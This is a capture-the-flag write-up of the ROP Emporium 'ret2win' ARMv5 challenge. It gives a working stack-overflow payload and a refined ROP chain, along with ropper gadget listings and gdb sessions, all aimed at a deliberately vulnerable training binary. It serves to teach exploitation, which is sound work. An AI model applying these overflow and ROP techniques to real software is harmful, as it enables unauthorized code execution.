# ret2win

As I begin the ARMv5 challenges, I've already completed the first seven of their
x86_64 counterparts. One would expect the first few to go quickly, then hit a
snag as I need to piece together gadgets on an architecture I don't know well.

Based on past experience, `ret2win` will probably just require an offset's worth
of garbage bytes followed by the address of a special function. It will be
interesting to see where tools need to be invoked differently.

## Where is `ret2win()`?

Let's try the same `nm` command as the [challenge description](https://ropemporium.com/challenge/ret2win.html).

```sh
$ armv5tel-unknown-linux-gnueabi-nm ret2win_armv5 | grep ' t '
00010464 t call_weak_fn
00010488 t deregister_tm_clones
000104ec t __do_global_dtors_aux
00010514 t frame_dummy
00010570 t pwnme
000104b4 t register_tm_clones
000105ec t ret2win
```

We found the `ret2win` address we wanted: 0x105ec. At first I ran vanilla `nm`
(for x86 targets); it still found the correct address, but the output also
contained junk entries.

## The Exploit

The challenge description said:

> It's worth confirming this before each challenge but typically you'll need 40
> bytes of garbage to reach the saved return address in the x86_64 binaries, 44
> bytes in the x86 binaries and around 36 bytes in the ARMv5 & MIPS binaries.

Let's live dangerously and just try it. For 36 bytes of junk we'll go with:

```txt
"AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD"
```

I think ARMv5 is a 32-bit architecture and -- by default -- is little endian.
Thus the address should be arranged like this:

```txt
"\xec\x05\x01\x00"
```

Put it all together and our exploit looks like this:

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | ./ret2win_armv5
bash: ./ret2win_armv5: cannot execute: required file not found
```

Well, there we go! Our first cross-architectural headache. My hunch is that our
problem is trying to run `./ret2win_armv5` directly rather than through
`qemu-arm`. In my host environment, I probably have the `binfmt` setup to do
just that, but we're inside a nix flake shell that I'm still learning to work
with.

### Watch Me Keep Stubbing My Toe :collision: :foot:

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | qemu-arm ./ret2win_armv5
qemu-arm: Could not open '/lib/ld-linux.so.3': No such file or directory
```

```sh
$ file ret2win_armv5
ret2win_armv5: ELF 32-bit LSB executable, ARM, EABI5 version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.3, for GNU/Linux 3.2.0, BuildID[sha1]=a82dade296415721f90684517d0e6259d4ba2905, not stripped
```

```sh
$ checksec ret2win_armv5
[*] '/home/------/rop_emporium_all_challenges/armv5/ret2win_armv5'
    Arch:       arm-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x10000)
    Stripped:   No
```

```sh
$ qemu-user ./ret2win_armv5
bash: qemu-user: command not found
```

```sh
$ qemu-arm ./ret2win_armv5
qemu-arm: Could not open '/lib/ld-linux.so.3': No such file or directory
```

### An Environmental Fix

Appropriate corrections for my `nix` environment were provided by *Gemini*
(Google, 2026). The exploit itself was correct to begin with. It was failing
because: (1) the ARMv7 toolchain I'd temporarily added to the environment was
incompatible with this ARMv5 challenge; and (2) QEMU needed a sysroot, which can
be specified with the `QEMU_LD_PREFIX` environment variable.

```sh
$ echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | qemu-arm ./ret2win_armv5
ret2win by ROP Emporium
ARMv5

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
Segmentation fault         (core dumped) echo -en "AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD\xec\x05\x01\x00" | qemu-arm ./ret2win_armv5
```

### A Clean Getaway? :car: :shower:

As a matter of professional pride, I would prefer to exit cleanly rather than
seg fault after getting the flag. The big hurdle is that, despite having written
some ARM shellcode about 5 years ago, I don't know the instruction set well.

Here is what `ropper` found, heavily redacted for length:

```sh
$ ropper -f ret2win_armv5
[INFO] Load gadgets for section: LOAD
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%

Gadgets
=======

0x00010648: add r4, r4, #1; ldr r3, [r5], #4; mov r2, sb; mov r1, r8; mov r0, r7; blx r3;
0x00010600: bl #0x3ec; mov r0, r0; pop {fp, pc};
0x000103a0: bl #0x464; pop {r3, pc};
0x0001065c: blx r3;
0x0001065c: blx r3; cmp r6, r4; bne #0x648; pop {r4, r5, r6, r7, r8, sb, sl, pc};
0x00010664: bne #0x648; pop {r4, r5, r6, r7, r8, sb, sl, pc};
0x00010664: bne #0x648; pop {r4, r5, r6, r7, r8, sb, sl, pc}; andeq r0, r1, ip, ror #17; andeq r0, r1, r4, ror #17; bx lr;
0x00010674: bx lr;
0x00010674: bx lr; push {r3, lr}; pop {r3, pc};
0x000104a4: bx r3;
0x000104a0: bxeq lr; bx r3;
0x00010494: bxeq lr; ldr r3, [pc, #0x10]; cmp r3, #0; bxeq lr; bx r3;
0x0001049c: cmp r3, #0; bxeq lr; bx r3;
0x000104f8: cmp r3, #0; popne {r4, pc}; bl #0x488; mov r3, #1; strb r3, [r4]; pop {r4, pc};
0x000105f4: ldr r0, [pc, #0x10]; bl #0x3d4; ldr r0, [pc, #0xc]; bl #0x3ec; mov r0, r0; pop {fp, pc};
0x0001064c: ldr r3, [r5], #4; mov r2, sb; mov r1, r8; mov r0, r7; blx r3;
0x00010604: mov r0, r0; pop {fp, pc};
0x000105cc: mov r0, r0; sub sp, fp, #4; pop {fp, pc};
0x00010650: mov r2, sb; mov r1, r8; mov r0, r7; blx r3;
0x00010554: mov r3, #0; mov r0, r3; pop {fp, pc};
0x00010504: mov r3, #1; strb r3, [r4]; pop {r4, pc};
0x0001055c: pop {fp, pc};
0x000103a4: pop {r3, pc};
0x0001050c: pop {r4, pc};
0x00010668: pop {r4, r5, r6, r7, r8, sb, sl, pc};
0x00010678: push {r3, lr}; pop {r3, pc};
0x00010508: strb r3, [r4]; pop {r4, pc};
0x000105d0: sub sp, fp, #4; pop {fp, pc};

57 gadgets found
```

On x86_64, the typical ROP gadget ends in a `ret` instruction. On ARM, a gadget
ends in... `bx`? `blx`? I don't know. I think `b` stands for "branch" and `l`
stands for "link." The `pop` instructions also catch my eye; they have
multiple operands like `{r3, pc}`. What on earth does that mean?

When I asked Google "is there a paper I can read on ROP in ARM architecture?",
it suggested Kornau 2009. I read the easy parts, including an excellent
"evolution of return-oriented programming," but the technical portions were
mostly over my head. I have yet to develop the intuition for the ISA itself to
read this thesis effectively. It is not a Hacker's How To Guide.

Then I asked Grok to teach me. That discussion spawned this repository's
[Practical ROP](../../docs/PracticalROP.md) cheatsheet.

As you make the leap from x86 `ret` gadgets to ARM, here is the fundamental rule
of thumb to keep in mind: In ARM, the `pop` instruction commonly performs
several pops; its operand is an 8-bit register list. See page A7-82 of the
*ARM Architecture Reference Manual* (ARM, 2005). Whereas an x86 gadget ending in
`ret` pops the subsequent bytes in an exploit into `eip/rip`, **to chain a
gadget on ARM, the address of the subsequent gadget is whatever got `pop`ped
into `pc` (the program counter).**

Therefore, in my humble opinion, ROP on ARM ought to henceforth be known by the
recursive acronym **POP (Pop-Oriented Programming)**.

#### Refining the Exploit

In my zeal to apply my newfound knowledge of `pop`ping the next gadget's address
into `pc`, I overlooked the fact that the `ret2win()` function was not a simple
`pop` gadget that would resume execution at the next address in the payload. I
scrolled both `ropper -f ret2win_armv5` output and
`armv5tel-unknown-linux-gnueabi-objdump -d ret2win_armv5 | less` for interesting
instructions and offsets. Then I tried this:

```sh
# Better version to avoid a segfault:
padding="AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDD" # 36 bytes
ret2win="\xec\x05\x01\x00"
gadget="\x5c\x05\x01\x00"   # `pop {fp, pc}` from ropper: 0x0001055c
junk="\xff\xff\xff\xff"     # useless filler for the fp register
resume="\x4c\x05\x01\x00"   # line after `bl pwnme` in objdump: 1054c
echo -en "${padding}${ret2win}${gadget}${junk}${resume}" | qemu-arm ./ret2win_armv5
```

The flag was printed, but the program still ended in a *Segmentation fault*.

Thus I began iterating in `gdb` like this:

1. Change `exploit.sh` to use QEMU's GDB stub:

    `echo -en "<variation of my ROP chain>" | qemu-arm -g 1234 ./ret2win_armv5`

2. Then in another terminal debug something like this:

    ```sh
    gdb ./ret2win_armv5
    (gdb) target remote :1234
    (gdb) b ret2win
    Breakpoint 1 at 0x105f4
    (gdb) c
    Continuing.
    Reading /nix/store/riy4v8vlhii33xcr4f768klc3zg00rg9-glibc-armv5tel-unknown-linux-gnueabi-2.44-57/lib/libc.so.6 from remote target...

    Breakpoint 1, 0x000105f4 in ret2win ()
    (gdb) disass ret2win
    Dump of assembler code for function ret2win:
       0x000105ec <+0>:	push	{r11, lr}
       0x000105f0 <+4>:	add	r11, sp, #4
    => 0x000105f4 <+8>:	ldr	r0, [pc, #16]	@ 0x1060c <ret2win+32>
       0x000105f8 <+12>:	bl	0x103d4 <puts@plt>
       0x000105fc <+16>:	ldr	r0, [pc, #12]	@ 0x10610 <ret2win+36>
       0x00010600 <+20>:	bl	0x103ec <system@plt>
       0x00010604 <+24>:	nop			@ (mov r0, r0)
       0x00010608 <+28>:	pop	{r11, pc}
       0x0001060c <+32>:	andeq	r0, r1, r0, lsr #15
       0x00010610 <+36>:	andeq	r0, r1, r0, asr #15
    End of assembler dump.
    (gdb) b *0x10608
    Breakpoint 2 at 0x10608
    (gdb) c
    Continuing.
    [Detaching after fork from child process 32298]

    Breakpoint 2, 0x00010608 in ret2win ()
    (gdb) x/8dx $sp
    0x407fd7a8:	0x44444444	0x00000000	0xffffffff	0x0001054c
    0x407fd7b8:	0x40833180	0x00000000	0x407fd944	0x00000001
    (gdb) i r    # info reg output was really long...
    (gdb) ni
    <Watch in dismay as my exploit crashed the program.>
    ```

All this ROP practice has honed my GDB skills. No longer do I have to ask Google
every time what the GDB command is to examine the stack.

Some iterations were interesting, like the time I called `ret2win()` a second
time before crashing. I removed the 0xffffffff padding bytes before the intended
return address. My process was a combination of "guess-and-check" and looking at
the effect on the stack and registers before `pop {r11, pc}` executed.

To be honest, my "clean" final version was lucky. I skipped the initial
`push    {fp, lr}` in `ret2win()` to effectively consume two stack values since
I couldn't find a `push {two registers}` gadget that didn't end in `pc` for the
same purpose. In `gdb` I watched my exploit leap into `__libc_start_call_main`
after printing the flag--**not** what I was expecting! But, it exited cleanly.

```sh
$ ./exploit.sh
ret2win by ROP Emporium
ARMv5

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
$ echo $?
0
```

## Lessons Learned

- Where to look things up in lieu of [Félix Cloutier](https://www.felixcloutier.com/x86/)?

    - Try the *ARM Architecture Reference Manual*. Unlike the Intel Manual,
    you'll need to register at arm.com to access the PDF. Also unlike the Intel
    Manual, it's a mere 1,138 pages rather than several volumes each of about
    that length.

- What is the equivalent of `ret`? From an oversimplified beginner's
perspective, find gadgets that end in `pop { [other register(s)], pc}` and add
4 bytes of data per register in the `pop` list. Whatever you `pop` into `pc` is
the address of the subsequent gadget.

- The `nm` command -- from a binutils targeting the wrong architecture -- can
still find correct offsets, but may return some garbage output as well. YMMV.

## References

- ARM Ltd. (2005). ARM Architecture Reference Manual. https://support.arm.com/documentation/ddi0100/i/?lang=en

- Google. (2026). Gemini (Dec 29 version) [Large language model]. https://gemini.google.com/

- Kornau, T. (2009). Return oriented programming for the ARM architecture [Master's thesis, Ruhr-Universität Bochum]. Zynamics. https://www.zynamics.com/downloads/kornau-tim--diplomarbeit--rop.pdf
